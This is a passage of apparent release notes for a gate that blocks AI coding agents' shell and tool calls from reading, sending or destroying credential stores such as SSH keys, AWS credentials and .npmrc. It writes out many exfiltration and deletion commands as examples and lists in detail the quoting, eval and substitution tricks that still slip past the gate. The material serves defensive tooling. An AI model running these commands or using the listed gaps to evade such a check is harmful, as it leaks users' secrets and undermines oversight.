  call it stands (one that has its name as a word or in one; where none does, where it is
  written); as it is defined the line stays where it was, and after a command that runs
  it and moves, or runs an alias whose value moves, the line stands where it was
  and where one run of those moves reaches (`alias go='cd src'; go; cat ../.npmrc` from `~/proj` is
  refused). A line bash's `trap` is
  given, and PowerShell's `trap` body, are read where each command after it stands and
  at the line's end. A line held in a
  word (`bash -c '...'`, `sh -c`, `eval`, `pwsh -c`, `powershell -Command`, `iex`,
  `Invoke-Expression`, `cmd /c`, `find -exec sh -c`) is read, to the third such line inside
  another, from the folders its command may stand in, and a variable given a relative path
  (`NPM_CONFIG_USERCONFIG=../../bob/.npmrc`) from where it is given and every command
  after. A tool's relative path is read from the folder the gate runs in. cmd's `%CD%` is
  the folder the line stands in, and a drive with a relative path after it (`C:..\..\bob`)
  is read as that relative path, at a word's start, after an option's colon
  (`-Path:C:..\..\bob`) and after a comma (`x,C:..\..\bob`). A line that may stand in
  more than 64 folders is refused where it holds a path that climbs; past them the folders
  that lead to no store are cut, whether the line stands there for certain or on a guess,
  and after a move that climbs from them any relative path is refused. After `;`, each
  move that may not happen doubles the folders the line may stand in: after seven moves
  into new folders a path that climbs is refused as unread
  (`cd a; cd b; cd c; cd d; cd e; cd f; cd g; cat ../x`; after six it is read), and where
  a move climbs as well any relative path is (`cd ..; cat notes.txt` after those seven
  moves; `cd p0; make; cd ..; cd p1; make; cd ..` and so on, 70 times, then `cat
  notes.txt`). Plain moves joined by `&&` do not double
  (300 of them, then `cat ../notes.txt`, pass). A line whose moves reach more than 64
  folders that may lead to a store, counted as 0.23.0 counts them (every other user's home
  folder as the home folder), is refused for that store; no folder cut or lost shrinks
  that count. Past 64 folders that may lead to a store that the line is followed into,
  each counted once however it is written (`~/../bob` and `/home/bob` are one), the line
  is lost there: a relative path read after them is refused, and a line that reads none
  passes, unless it also defines an alias or a function that climbs, called or not
  (`alias up='cd ..'; cd d0; cd d1` and so on to `cd d39`, then `make`, is refused; without
  the alias it passes).
  Where the gate's own home folder is outside the standard places (`/home`, `/Users`,
  `C:\Users`, `/root`), a folder beside it is another user's home folder only on a path
  through the home folder: `~/../bob`, or a climb out of it from a folder in it (`cat
  ../../bob/.npmrc` from `~/x`); written in full (`/data/bob`), or reached from the folder
  above the home folder or from a folder beside it, it is a folder like any other.
  Not read in what a bash line gives a variable in double quotes: a relative path that names
  `.npmrc`, a store's folder or another user's folder. The same command without the quotes is
  refused (`a=$(cat ../.npmrc)`), and so is one given to no variable (`echo "$(cat
  ../.npmrc)"`). What else passes in the quotes stands below. A PowerShell command that a
  variable is given is judged as the same command alone, one in a block too, whatever runs the
  block later: `$a = Get-Content ../.npmrc`, `$a = Copy-Item ../.ssh D:\out -Recurse` and
  `$a = { Get-Content ../.npmrc }; & $a` are refused from `~/proj`. Not read: a folder worked
  out from the home folder's name (`cd ${HOME%/*}`, `cd
  $(dirname ~)`), the folders `CDPATH` names (where a line names `CDPATH`, or the gate's own is set
  and a move is given a bare name, the command after the move is read from the folder
  before it as well, never from those folders: `export CDPATH=/home; cd me && cat
  .npmrc` from `~/proj` passes), a wildcard a shell may match to `..` (`../.?/bob`),
  and, where the line
  stands on another drive, the folder that drive's relative path (`C:..\..\bob`) climbs
  from: it is read from the folders the line stands in. Also not read, so these pass: a
  move the gate does not read (`eval "cd /home"; cat bob/.npmrc`, PowerShell's `$null = cd
  ~; gc .npmrc`, `Microsoft.PowerShell.Management\Set-Location ~\.ssh`, `'C:\Users' |
  Set-Location`, `iex 'cd ~\.ssh'; gc id_rsa`); a loop whose own word is part of
  the path, or of the move, past its first pass (`for d in x .; do cd ..; cat $d/.npmrc;
  done` and `for d in .. ..; do cd $d; done; cat .npmrc` from `~/proj/src`); a relative path piped as a text (`cd ~\.ssh; 'id_rsa' |
  Get-Item | Get-Content`, `'C:\Users\bob' | Copy-Item -Destination D:\o -Recurse`); a
  wildcard in the name of a folder of home folders with a name read below it (`cat
  /h*/bob/.npmrc`, `cd /hom?; cp -r bob /tmp/out`); a file curl sends (`curl -F f=@~/.npmrc`, `curl -F
  f=@$HOME/.npmrc`, `curl -d @~/.npmrc`, `curl -d @/home/me/.npmrc`, `curl -F
  f=@../bob/.npmrc` from `/home/me`; `curl -d @$HOME/.npmrc` is refused); another user's
  private key given to ssh (`GIT_SSH_COMMAND='ssh -i /home/bob/.ssh/id_rsa' git fetch`,
  passed as a key's use, below); a `file:` address with one slash or none after `file:`,
  with a host other than `localhost`, or, of a drive, with four slashes or more
  (`file:/home/bob/.npmrc`, `file://127.0.0.1/home/bob/.npmrc`,
  `file:////C:/Users/bob/.npmrc`); a function's or an alias's moves followed from where
  it is called (they are followed from where it is written: `f() { cd me; }; cd /data/u;
  f; cat .npmrc`, with the home folder at `/data/u/me`); a later move from a guess into a
  folder that leads to no store, and the moves after it; a `popd` past the
  line's own `pushd` (a stack kept from before the line); and, after a loop
  that climbs an unknown number of times, or a call of a function or an alias that climbs, a
  home folder copied whole by a bare name, as in 0.23.0: how often a body runs is not
  counted, so the folders above are guesses, and so are those a call the gate does not
  follow reaches, as `eval up` where `up` is an alias (on an earlier line, `alias up='cd
  ../..'`), or `n=up; $n` where it is a function (from `~/proj`, `for i in $(seq 2); do cd ..;
  done; cp -r bob /tmp/out`; from `~/proj/src`, `up() { cd ..; }; up; up; up; cp -r bob
  /tmp/out` and `alias up='cd ..; cd ..; cd ..'; up; cp -r bob /tmp/out`). The same climb
  written out is refused (`cd ..; cd ..; cp -r bob /tmp/out`), also on a line that defines a
  function or an alias, and so is a store named after the loop (`for i in $(seq 2); do cd ..; done; cat bob/.npmrc`). `~+` is the folder the line
  stands in, `~-` the one it stood in before (read as each folder the line stood in before
  the command), and a bare `cd` goes to the home folder. `$env:APPDATA` and `GetFolderPath('ApplicationData')`
  are `~\AppData\Roaming`; `$env:LOCALAPPDATA` is taken to be `~\AppData\Local` and
  `$env:TEMP` and `$env:TMP` to be `~\AppData\Local\Temp`, the Windows defaults, so a path
  that climbs out of them (`$env:TEMP\..\..\..\.npmrc`) is read from the home folder. A
  drive or a link the line makes of the home folder (`New-PSDrive`, `subst`, `mklink`,
  `New-Item -ItemType Junction` or `SymbolicLink`, `ln -s`) stands for it after, on that
  line; one made by an earlier call is not known. Each
  spelling is read in one function (`spelled_homes`) for a shell line and a tool's path
  alike. A store's path is read with the variables that move a store as the gate's own
  environment has them (`AWS_SHARED_CREDENTIALS_FILE`, `KUBECONFIG`, `GNUPGHOME`,
  `CODEX_HOME`, `CLAUDE_CONFIG_DIR`, `DOCKER_CONFIG`, `AZURE_CONFIG_DIR`,
  `CLOUDSDK_CONFIG`, `GH_CONFIG_DIR`, `XDG_CONFIG_HOME`, `PGPASSFILE`, `NETRC`,
  `NPM_CONFIG_USERCONFIG`, `APPDATA`), and a value the line sets is read path by path where
  it is a list (`KUBECONFIG=a:b`, `a;b`). Wildcards are tried against the stores' own
  names, the names of their folders (`tar czf x.tgz ~/.ss?`, `zip -r x.zip ~/.a*`) and
  the folders that hold them (`~/.c*`, `/ho*`, `C:\U*`). A relative name is read from each folder its own command may stand in, as above, after a
  move with `cd`, `chdir`, `pushd`, `Set-Location`, `sl`, `Push-Location`; with a program's
  own option, which moves only that program, `tar`,
  `bsdtar` and `gtar` `-C` or `--directory`, `git -C`, `make -C` or `--directory`, `env -C`
  or `--chdir`, `sudo -D` or `--chdir`; from `robocopy`'s first folder; and from
  `os.chdir` or `process.chdir` in `python -c` or `node -e`. `$PWD`, `$OLDPWD`, `$(pwd)`
  and `(Get-Location)` stand for the folder the line moved into, never for a root. Also
  read: a store's file or folder in its Windows short name (`CREDEN~1`, `AWS~1`, taken
  for each store whose long name may be given it), `printf -v NAME` and `-OutVariable` as
  assignments, an array's items as its values (`f=(~/.ssh); tar czf x.tgz "${f[@]}"`),
  bash's `$_` after a print, a
  PowerShell provider item (`${C:\Users\me\.npmrc}`) as a read of that file, a container's
  bind mount (`docker`, `podman` or `nerdctl` with `-v`, `--volume` or `--mount
  src=`/`source=`, a Windows `C:\...:/k` too) as the folder it mounts, a path `python -c`
  or `node -e` builds with `os.path.join`, `path.join`, `expanduser`, `os.homedir()`,
  `Path.home()` and `/`, or `+`, an MCP tool's input wrapped in `arguments` or `args` (a
  dictionary is read for its paths; a list, or `program` with `args`, is read as the
  command line it makes), and `Grep`'s `glob` read below its `path` (a glob that leaves
  names out, `!*.pub`, keeps it to no name, and a comma list, `*.pub,id_rsa`, is each of
  its names). A file tool's path longer than 4,096 characters is read with its `.` and
  `x/..` parts taken out and refused where it is still that long. A search or a listing
  that names no folder (`grep -r x`, `rg x` and `ack x` first in its pipeline, `git grep
  x`, which searches the folder `git -C` names where one is given, `find` with no start,
  `du`, `ls`, `gci`) is of the folder the line stands in, and so is one whose output the
  line hands on (`cd ~/.ssh; cat $(ls)`, `` cd ~/.ssh; cat `ls` ``, `Set-Location ~\.ssh; gc
  (gci)`); a name worked out when the line runs, in a store's folder the line moved into,
  is any file there (`cd ~/.aws && cat $x`), as `cat ~/.aws/$x` is. That holds for every
  program, so a line in a store's folder that gives such a name to one reading no file is
  refused too (`cd ~/.ssh; ssh $host`, `cd ~/.kube; kubectl get pods -n $ns`), and so is
  a quoted program text holding a `$` there (`cd ~/.aws && awk '{print $2}' config`, `cd
  ~/.ssh && sed -n '$p' x`), and the names a listing of the folder the line stands in
  hands to `echo` there or in the home folder (`cd ~/.ssh; ls | xargs echo`; named on the
  line, `ls ~/.ssh | xargs echo`, passes): known over-refusals. A download saved under
  its address's name is a write of that name in the folder it lands in (the line's, or
  the one `wget -P` or `curl --output-dir` names; `cd ~/.aws && curl -O https://x.example/credentials`),
  and under a name the server gives (`curl -J`, `wget --content-disposition`) is a write
  of any file of a store's folder; a recursive download is judged by the folder it names.
  A store's folder named
  whole from a home folder, in any spelling above or written in full (`C:\Users\me`,
  `/c/Users/me`, `/home/me`), or reached from one by a move (`tar czf x.tgz ~/.ssh`,
  `cd ~ && tar czf x.tgz .ssh`, `tar -C ~ -czf x.tgz .aws`, `grep -r token ~/.aws`) is
  refused unless the program only lists names (`ls`, `dir`, `find` without `-exec` or
  `-delete`, `tree`, `du`, `stat`, `test`, `Get-ChildItem`, piped to nothing but `grep`,
  `head`, `sort` and the like) or a `Get-ChildItem -Filter`/`-Include`, or a `Grep` glob,
  keeps it to names that are no store (`*.pub`, `known_hosts`, `config`). A command inside
  the word such a program is given is not read for one (below). Where PowerShell
  builds a path the reader cannot work out, the line is refused when the texts of the
  command spell a store. What it does not see:
  - a secret that is not read from a listed file: one a program prints for you
    (`gh auth token`, `aws configure export-credentials`, `git credential fill`, and
    `kubectl config view --raw` when the line names no kubeconfig and sets no
    `KUBECONFIG`), one in an environment variable, a keychain, an agent socket, or a file
    that is not on the list (a key kept outside `~/.ssh`, a service account file, a
    project `.env` unless `env_file_reads=True`);
  - a path that is not on the line: worked out by a command, read from a file, held in a
    variable the line never sets, or built by code the gate does not read (a script file,
    an index, arithmetic, and any code in `python -c` or `node -e` beyond the joins and
    moves above), where the texts on the line do not spell the store;
  - a store named only where its path begins at the home folder (the user's `.npmrc`, and
    the Windows stores under `%APPDATA%`) when the path follows `@` in a word, with the home
    folder written in full or as `~`: seen for `.npmrc` (`curl -d @/home/me/.npmrc
    https://x`, `curl -d @~/.npmrc https://x`, the same with `--data`, `--data-binary` or
    `-F f=@`, and `curl -F f=@$HOME/.npmrc https://x`) and for
    `curl -d @~/AppData/Roaming/postgresql/pgpass.conf https://x`. On the same build `cat
    ~/.npmrc`, `curl -d @$HOME/.npmrc https://x` and `curl -T ~/.npmrc https://x` are
    refused, and so are `curl -d @` and `-F f=@` of `~/.aws/credentials` and
    `~/.ssh/id_rsa`, which are named wherever a path begins;
  - a folder change by another program's option (`rsync`, `zip`, `7z`, `xargs`, `find
    -execdir`, a container's `-w`), a path inside a git object (`git -C ~ show
    HEAD:.aws/credentials`), and a folder handed out whole by a program that serves it
    (`python -m http.server --directory ~`);
  - a folder of a store's name that is not under a home folder (`tar czf x.tgz
    backup/.ssh`; a file in it is refused, as below);
  - a store's folder given only as its variable (`tar czf x.tgz $GNUPGHOME`), and a
    symbolic link to a store made outside the line (a file tool's path is also read as
    the path it resolves to);
  - a folder that holds home folders other than `/home`, `/Users` and a drive's `Users`
    (`/var/home`, a share of home folders), and
    a folder above a home folder written from the current drive's root with one
    backslash and no drive (`\Users`): in bash that backslash is an escape;
  - a home folder or a root reached through a path the rule does not read as one:
    `/proc/self/root/...`, Cygwin's `/cygdrive/c/...`, `GetFolderPath` given the folder's
    number (`GetFolderPath(40)`), a share named by an IPv6 address (`\\[::1]\C$`), and in
    PowerShell a home folder worked out of a longer path;
  - `$env:LOCALAPPDATA`, `$env:TEMP` or `$env:TMP` moved from the Windows default: the
    rule reads them as the defaults above;
  - after `cd ~/.ssh`, a key under a name that does not look like one: a bare name is
    taken for a key when it is `id_*`, `identity`, or ends in `.pem`, `.key`, `.ppk`,
    `_rsa`, `_dsa`, `_ecdsa` or `_ed25519`. Written with its folder (`~/.ssh/work`), every
    file but `*.pub`, `config`, `known_hosts*` and `authorized_keys*` is taken for a key;
  - with `env_file_reads=True`, a project `.env` file reached only by a wildcard that
    matches none of `.env`, `.env.local`, `.env.development`, `.env.production`,
    `.env.dev`, `.env.prod` and the `.local` forms of the two long names (`cat .env.st*`
    for `.env.staging`); a name written out (`.env.staging`) is refused;
  - the Windows folders of Terraform and GnuPG: only the paths under the home folder
    (`~/.terraform.d/credentials.tfrc.json`, `~/.gnupg`) are listed. The Azure CLI's
    files are the token cache (`msal_token_cache.json` or `.bin`), its service principal
    secrets (`service_principal_entries.json` or `.bin`) and the older `accessTokens.json`;
    `azureProfile.json`, `msal_http_cache.bin` and `config` hold no secret and pass;
  - a store's names, existence and metadata: a tool that gives only those (`Glob`, `LS`,
    an MCP server's `list_directory`, `list_directory_with_sizes`, `directory_tree`,
    `search_files`, `get_file_info`) passes, a store's file named too, as `ls`, `stat`,
    `test -f` and `Test-Path` do in a shell;
  - a store written by a vendor's own login tool (`aws configure`, `gcloud auth login`,
    `docker login`, `gh auth login`): the line names no store.
  - after a move that may not have happened, a whole folder taken without naming a store:
    another user's home folder (`cd build; cd ../..; cp -r bob /tmp/out` from `~/proj`), and
    your own home folder or its `.config` (`cd build; cd ..; cp -r .config /tmp/out` from
    `~/proj`); a store named there is refused;
  - an unquoted name that is empty, which is the home folder to bash: `cd $d; cat .npmrc`
    from `/srv/app` passes, and may read the home folder's;
  - a value whose first part is a wildcard, as a path from where the line stands: `x='.np*'
    sh -c 'cat $x'` from the home folder passes;
  - a commit message whose quote is closed by an escape the gate does not read as one: the
    commands after it are taken for the message (`git commit -m "x \" -m "; cat ~/.npmrc;
    echo " y"`);
  - a here-string fed to a shell, for the consent rule (`bash <<< 'recusal init
    --allow-cleanup yes'`);
  - a loop inside a line held in a word, where the loop's word builds the name of a one-file
    store in the home folder: `bash -c 'for f in npm x; do cat ~/.${f}rc; done'` (a store in
    a folder is refused there, `~/.$f/credentials`);
  - PowerShell: a store's folder built by `Join-Path` and piped on (`Join-Path $HOME .aws |
    Get-ChildItem | Get-Content`), and a command in bare `( )` in many places (`echo (tar cz
    ~/.ssh)` and `$a = (tar cz ~/.ssh)` are refused);
  - **A command in `$( )` or in backticks is not read for every store.** The examples are
    lines we asked the gate; the kind is wider than its examples.
    1. *In double quotes, where the line gives its output to a name.* A store's folder or
       another user's home folder taken whole passes (`a="$(tar cz ~/.ssh | base64)"`,
       `a="$(tar cz ../../bob | base64)"`), and so do files of several stores, some of them
       in backticks too: an SSH key with a name of your own, the AWS sign-in caches,
       gcloud's `legacy_credentials`, GnuPG's private keys, and, by any path but `~`,
       `.npmrc` (`a="$(cat ../.npmrc)"`) and the files under `%APPDATA%`.
       `~/.aws/credentials` and the usual SSH key names are refused, but written as a
       default they pass as well (`TOKEN="${TOKEN:-$(cat ~/.aws/credentials)}"`). Without
       the quotes each is refused (`a=$(cat ~/.ssh/deploy_key)`).
    2. *In the word given to a program that only lists, makes, enters or tests a folder, or
       to `chmod` or `chown`.* A store's folder taken whole passes, and a store's file where
       the `chmod` takes rights away. `cd "$(tar cz ~/.ssh)"` and `cd $(cat ~/.ssh/id_rsa)`
       are refused.
    3. *In the quoted pattern of a search* (with `-e` or without the quotes it is refused),
       *as the key of `ssh -i`*, *as a copy's destination*, and, for the home folder taken
       whole, *in a message*.
  - **A command in backticks can still pass where the same in `$( )` is refused.** Outside
    double quotes, where letters stand straight after the closing backtick and no name is
    given the command (`echo $(cat ../.npmrc).txt` and ``echo `cat ../.npmrc` `` are
    refused). And where the value it is given in begins with `~` (`a=~$(cat ../.npmrc)` is
    refused).
  - **A quote the shell reads as a letter can still hide what follows it, inside two kinds of
    text.** On the line itself an escaped apostrophe, an apostrophe in a comment or in a
    here-document, and a name given an empty value written as nothing no longer hide the
    commands after them (`echo it\'s; cat ~/.npmrc` and `LC_ALL= cat ../.npmrc` are refused).
    They still can:
    1. *in a line given to another shell as text*, by `bash -c`, `sh -c`, `eval` or `ssh`;
    2. *in the body of a here-document that the line only prints or writes to a file*, also
       where the line then runs the file. A body that holds the read alone is refused (`cat >
       run.sh <<'E'`, `cat ~/.npmrc`, `E`). In a here-document given to a program (`bash
       <<'E'`), the body is read and the line refused.
  What it costs: it refuses a line that names a store's file whatever the line does with
  it, so `ssh-keygen -f ~/.ssh/id_ed25519`, `scp -i ~/.ssh/id_rsa`, `export
  KUBECONFIG=~/.kube/config`, `cat ~/.npmrc`, `rm ~/.aws/credentials`, a write to one of
  the files and `grep -r x ~/.claude` are refused; so is a file named like a store in a
  folder named like its folder anywhere (`backup/.aws/credentials`, any file but the
  ordinary four in any `.ssh` folder). A line is read in more than one way and refused if
  any reading names a store: `cat ~/.ssh/{config,known_hosts}` is refused (as written, the
  folder stands whole before the group), and a folder the line moves into counts for every
  relative name on the line, before the move as well as after: in a folder of home
  folders (`cd /home`, `cd C:\Users`, or a climb there, `cd ../..` from `~/proj`) each
  relative word may be a user's home folder, so `cd /home && git status` and `cd ../..;
  npm test` are refused, as `git status /home/bob` is. A PowerShell listing handed
  to another command is read as the names it can give: copied or moved (`CopyTo`,
  `MoveTo`, `Move-Item`, `Compress-Archive`), the items of `gci ~ -Force` are the stores in
  the home folder, and the line is refused; removed, emptied or overwritten
  (`Remove-Item`, `Delete()`, `Clear-Item`, `Set-Content -Value x`, `Expand-Archive`), the
  line is refused too, as a store can't be destroyed or replaced either (`gci .codex |
  Remove-Item`); a listing whose items are only named (`Select-Object Name`, `% {
  $_.Name }`, `% FullName`, `Sort-Object`) passes, of a store's own folder too (`gci
  ~\.ssh | % Name`), and so does one property of a store's file that is its name or its
  metadata (`(Get-Item ~\.aws\credentials).Length`, `.LastWriteTime`); a method called on
  one (`.OpenText()`, `% Delete`) is refused. A wildcard in `~/.ssh` is tried
  against the names keys are commonly given, so `cat ~/.ssh/k*` is refused (`key.pem`)
  where `cat ~/.ssh/kn*` is not. A store's folder written as one piece of a path that a
  form joins is the folder named whole: `[IO.Path]::Combine("$HOME/.ssh",'config')`,
  `'{0}/{1}' -f "$HOME/.ssh",'config'` and `Join-Path ~/.ssh config | Get-Content` are
  refused; only `Join-Path <folder> <plain name>` with nothing after it and nothing piped
  from it is read as the file it makes. What passes: a listing of names; a check that a
  file is there or of its metadata (`test -f`, `[ -f ]`, `Test-Path`, `Get-Item`,
  `Get-ItemProperty`, `Get-Acl`) with nothing piped from it but a filter, `Out-Null` or
  one property that is a name or metadata (`| % Name`, `| Select-Object Name`), and a
  PowerShell line that is only such a check and keeps or tests its answer (`$x = Test-Path
  STORE`, `(Test-Path STORE)`, `if (Test-Path STORE) { 'yes' }`, `if ((Get-Item
  STORE).Length -gt 0) { 'yes' }`, `[IO.File]::Exists(STORE)`); names listed and only
  printed (`ls ~/.ssh | xargs echo`, `find ~ -name x -print0 | xargs -0 ls -l`, `ls ~/.ssh
  | while read f; do echo "$f"; done`); a private key
  given to `ssh` (`-i KEY`, `-iKEY`, `-o IdentityFile=KEY`, also inside
  `GIT_SSH_COMMAND="ssh -i KEY"` or `core.sshCommand`) or to `ssh-add`, whatever else the
  line does with ssh; a `chmod` whose mode takes rights away or gives them to the owner
  only (`600`, `0400`, `go-rwx`, `u=rw,go=`), given a store's file or a wildcard in a
  store's folder (`chmod 600 ~/.ssh/*`), and an `icacls` that only takes rights away
  (`/inheritance:r`, `/remove`, `/deny`); and `kubectl` or `helm --kubeconfig <path>` (or
  `--kubeconfig=<path>`) as the whole of a simple command, without `--raw` or `--flatten`;
  and files copied into a store's folder by `cp`, `install`, `copy` or `Copy-Item` with no
  `-r`, `-a` or `-Recurse`, where each is named and none may be a store (`cp id.pub
  ~/.ssh/`, `cp -t ~/.ssh known_hosts`, `cp notes.txt ~/.aws/`). Any other name in `~/.ssh`
  may be a key, so `cp /tmp/x ~/.ssh/` is refused, and so are a tree (`cp -r /tmp/x
  ~/.aws`, which makes that folder of what it holds where it is not yet) and a move into a
  store's folder. Only a key file is used
  this way: `ssh -i ~/.aws/credentials host`, `ssh-add ~/.aws/credentials`, `chmod 644
  ~/.aws/credentials` and `chmod 777 ~/.ssh/id_rsa` are refused, and so is every use on a
  line that may give a program's name another meaning (an alias, a function, `eval`
  other than of `ssh-agent`'s output, `source`, `Invoke-Expression`, a `PATH=`). A
  quoted `git commit` or `gh pr` message, a word that `echo` or `printf` only prints, and
  the pattern of `grep`, `rg`, `findstr` or `Select-String` are not taken for paths. A
  command in `$( )` there still runs, and what it reads can pass, as above.
  `credential_reads=False` turns the rule off. The earlier rule `secret_write_via_bash` no
  longer takes `.env.example`, `.env.sample`, `.env.template` and `*.pub` for secret files.
- **Every item of a home folder is refused for what it is (Beta).** A home folder holds the
  credential stores, so `credential_read` refuses one, in any spelling above, given to a
  program that copies, moves, archives, removes or reads what it holds, whatever is on
  disk: `cp -r ~ /tmp/x`, `tar czf x.tgz ~`, `rm -rf ~/*`, `Compress-Archive ~ x.zip`,
  `gci ~ -Force | Remove-Item`, `gci $env:APPDATA\..\.. -Force | ri`, and a copy that
  empties its destination onto one, which removes what the folder holds and the source
  does not (`rsync -a --delete /tmp/empty/ ~/`, `robocopy C:\empty %USERPROFILE% /MIR` or
  `/PURGE`). A store cannot be replaced, so a copy, a move or an unpacking into one is
  refused as an overwrite where what lands there is not named on the line or is a store:
  what an archive holds (`unzip x.zip -d ~`, `tar -xzf x.tgz -C ~`, `Expand-Archive
  -DestinationPath ~`, `7z x x.7z -o$HOME`, `unrar x x.rar ~/`, and `unzip`, `tar -x`,
  `7z x`, `unrar x`, `cpio -i`, `jar x`, `ar x`, `pax -r` (`-rv`, `-rvf` too), `python -m
  tarfile -e` or `zipfile -e` (with options before `-e` too), and `git pull` (also after
  git's own options, `git -c x=y pull`, `git --git-dir=.git pull`) run in the home folder
  itself or by `git -C ~`, also run by a wrapper, `sudo`, `nice`, `env`, `command`,
  `timeout`, `xargs` or `busybox`, the folder glued to its option, `tar -C/home/me`,
  `unzip -d/home/me`, `cpio -D/home/me`, and `Expand-Archive` with no destination, which
  unpacks into a folder named as its archive, so `cd ~; Expand-Archive .ssh.zip` makes
  `~\.ssh`), a file uncompressed onto a store (`gunzip ~/.aws/credentials.gz`, `xz -d`,
  `bunzip2`, `zstd -d`, `gzip -d`), what a
  folder holds (`cp -r /tmp/x/. ~`, `cp -rT /tmp/x ~`, `rsync -a /tmp/x/ ~`, `robocopy`,
  `xcopy`), a wildcard that may take a store's name (`cp /tmp/x/.* ~`, `cp -r
  /tmp/x/.aw? ~`), a name worked out when the line runs (`cp $SRC ~`), a store's folder
  or a folder that holds stores named, a remote one too and with Windows' trailing dot
  (`mv /tmp/.aws ~`, `cp -r /tmp/.config ~`, `cp -r /tmp/gcloud ~/.config`, `scp -r
  host:.aws ~`, `cp -r /tmp/x/.ssh. ~`), and anything put into a folder of home folders
  (`cp -r /tmp/x/me /home`, `cp -r /tmp/bob ~/..`). What it does not know: an unpacker or
  a copier outside these lists, run in a home folder or given one, is judged by the names
  on its line only. So are the other git commands that write a work tree (`git merge`,
  `git stash pop`, `git reset --hard`, `git checkout -f`) run in a home folder, and a
  store's folder copied or moved into a drive's root (`cp -r /tmp/.aws /`, `Copy-Item
  C:\tmp\.aws -Destination C:\ -Recurse`), where the gate reads no store's place. The
  same holds for every other folder that holds stores. The folder `.` where the line stands in a home folder (`cd ~ && cp -r .
  /tmp/x`, and `git add .`, `git add -A` or `git add --all` run from the home folder
  itself) and a wildcard over every item (`~/*`, `~/.*`) count as the folder.
  It passes where the folder is only listed, made, entered or given an owner (`ls ~`, `cd
  ~`, `gci ~ -Force | Select-Object Name`, `gi ~ | gci -Force`); where it is a destination
  and each
  item put there is named on the line and none is a store, a store's folder or a folder
  that holds stores (`cp report.pdf ~`, `cp -t ~ a b`, `cp -r /tmp/project ~`,
  `Copy-Item x -Destination ~`, `cp *.pdf ~`); where a path is built on it (`Join-Path`,
  `[IO.Path]::Combine`, PowerShell's `-f` after a quoted text, `'{0}/x' -f $HOME`, and code
  that joins a name to it, `os.path.join(os.path.expanduser('~'), 'proj')`); and where it is
  spelled in a prompt or a message: what an agent's program is given (`codex exec "..."`,
  `claude -p "..."`), `-m` of a program known to take a message there (`git commit -m
  "..."`), and `--message`, `--title`, `--body` or `--prompt` of any program that does not
  copy, move, archive, send or delete (`gh pr create --title "..." --body "..."`).
  It also passes, though the line takes it, in three forms: a home folder whose name has a
  blank, given to one of those four options of a program the gate does not know, is taken
  for a text; a folder after an option that is a separator of a program a file on the line
  is named like is taken for the separator; and, in PowerShell or for an MCP tool, a folder
  after `-f` is taken for a format's value where a file named like a format's place stands
  before it.
  Refused though it takes nothing: `~` written apart as a separator (`cut -d '~' -f 2 f`;
  `cut -d'~' -f2 f` passes), and `cp -rt ~ src`, where `cp -r src ~` passes. A store the line
  names is the finding before the home folder's.
- **Every item of another folder that holds stores is refused the same way (Beta).** The
  folders between a home folder and a store that are no store's own folder (`~/.config`,
  which holds the GitHub CLI's, gcloud's and Git's stores, and on Windows
  `~\AppData` and `~\AppData\Roaming`, worked out from the list of stores), and the
  folders above a home folder (`~/..`, `/home`, `/Users`, `C:\Users`, `/`, and a drive's
  root: `C:\`, `/mnt/c` and, on Windows, `/c/`, on another system a folder like any other),
  are judged as a home folder is (`/c` with nothing after it only where it is given to `cp`,
  `mv`, `rsync`, `scp`, `tar`, `zip`, `rm` or `install`: given to another it may be a
  cmd.exe switch, and passes; on Windows any one letter counts, so `rm /x` is refused
  there): `cp -r ~/.config /tmp/x`, `tar czf x.tgz
  ~/.config`, `grep -r token ~/.config`, `Copy-Item -Recurse $env:APPDATA x`, `cd ~/proj
  && cp -r ../.. /tmp/x`, `tar czf all.tgz /home` and `grep -r token /` are refused, as
  "every item of a folder that holds credential stores". A program's own folder under
  them holds no store and passes (`cp -r ~/.config/nvim /tmp/x`, `tar czf x.tgz
  ~/.config/myapp`), as do the uses that pass for a home folder (`ls ~/.config`, `cp
  settings.json ~/.config`, `find / -name '*.log'`, `du -sh /`), while an unpacking into
  one is refused as for a home folder (`tar -xzf a.tgz -C /`, `unzip x.zip -d /`). A
  `/` that is no folder passes: arithmetic (`expr 4 / 2`), a separator (`cut -d /`, `awk
  -F/`, `sort -t /`), a cmd.exe switch (`robocopy src x /E`). So does the whole disk given
  to a program the gate does not know, where `rsync -a / h:b` and `rclone copy ~ r:b` are
  refused, as are `find / -exec cat {} \;`, `find / -delete` and `find / -name x | xargs
  cat`, which hand on what they find. A tool is
  judged the same way, on every one of these folders and on a home folder: one that reads
  what is in files (`Grep` in every output mode, `Read`, an MCP server's `read_file` and
  `read_multiple_files`) or moves them (`move_file`) is refused one, as it is a store's
  folder, and `Grep` given no `path` is read for the folder it runs in (refused in a home
  folder, passed in a project); a tool that gives names or metadata only (`Glob`, `LS`,
  `list_directory`, `list_directory_with_sizes`, `directory_tree`, `search_files`,
  `get_file_info`) passes. `Grep`'s `glob` is read down the folders as the search goes,
  so a search filtered to any name is refused too, of a home folder or of a folder above
  one or between one and a store (`/home`, `/`, `C:\Users`, `~\AppData`): a store's
  folder such as `~/.ssh` may hold a file of that name. The refusal names a store only
  where the glob is that store's own name written out (`credentials`); otherwise it
  names the folder searched.
- **A Codex patch that reaches a credential store is refused (Beta).** In the Codex gate's
  configuration, `credential_read` judges every file an `apply_patch` adds, updates,
  deletes, moves onto or moves away from, as a `Write` of that file is judged: the
  absolute path it lands on and the one a link resolves it to. Codex takes a patch path as
  written, so a relative path is under the folder Codex patches in and `~` there is a
  folder of the project: `~/.npmrc` in a patch is no store, while a name that is a store in
  any folder (`.aws/credentials`) is refused there as everywhere. A header in other
  spacing or case (`***  Add File:`, `*** add file:`) is read as its header, and a patch
  with a header whose path cannot be read is refused whole (`patch_unreadable`). A file
  moved onto a store, by a patch's `Move to` or a tool's `destination` (`move_file`), is
  said to be overwritten, as `mv x STORE` is.
- **The refusal names what the call does to the store.** `refusing copy of the AWS shared
  credentials file: ~/.aws/credentials`, `refusing remove of every item of a home folder,
  which holds credential stores: ~`. The action is read, copy, overwrite, move, remove,
  archive, write, send, edit or list, taken from the program that names the store, a `>`
  or `<`, a copier's destination, what a listing hands its items to, a .NET method, a loop
  or a value's next acting program, a tool, or a patch's operation; it is `use` where the
  line does not say (`python x.py ~/.npmrc`). The words are a guide for the person reading
  the refusal; the finding's context holds the store and the path as written, as before.
- **Exception text is quoted by default.** When a policy, the input fingerprint or the
  audit write raises, the deny reason the model reads and the finding stored on the audit
  record include the exception's text, which can carry whatever its raiser put there (a
  connection string, a credential, a row). `safe_errors=True` on `decide`,
  `run_pretooluse_hook`, `gate_tool_use` and `tool_confirmation` replaces that text with a
  stable code and the exception's class. The Claude Code plugin, the gate script
